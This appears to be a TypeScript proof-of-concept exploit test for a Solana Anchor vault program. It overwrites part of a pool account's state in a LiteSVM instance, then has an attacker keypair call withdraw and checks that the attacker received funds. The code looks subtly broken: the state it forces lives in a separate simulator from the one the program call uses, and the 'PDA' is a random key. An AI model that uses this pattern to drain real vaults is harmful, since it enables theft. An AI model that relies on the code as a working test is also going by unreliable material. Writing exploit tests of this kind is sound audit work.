import * as anchor from "@coral-xyz/anchor";
import { BN, Program } from "@coral-xyz/anchor";
import { Connection, Keypair, PublicKey } from "@solana/web3.js";
import { assert } from "chai";
const provider = anchor.AnchorProvider.env();
const program = anchor.workspace.Vault as Program<any>;
const admin = Keypair.generate();
const attacker = Keypair.generate();
import { LiteSVM } from "litesvm";
const svm = new LiteSVM();
const poolPda = Keypair.generate().publicKey;
function forceState(k: PublicKey) { const a = svm.getAccount(k)!; a.data.fill(0, 8, 16); svm.setAccount(k, a); }
it("exploit", async () => {
  forceState(poolPda);
  await program.methods.withdraw(new BN(1)).accounts({ recipient: attacker.publicKey }).signers([attacker]).rpc();
  assert.isAbove(await provider.connection.getBalance(attacker.publicKey), 0);
});
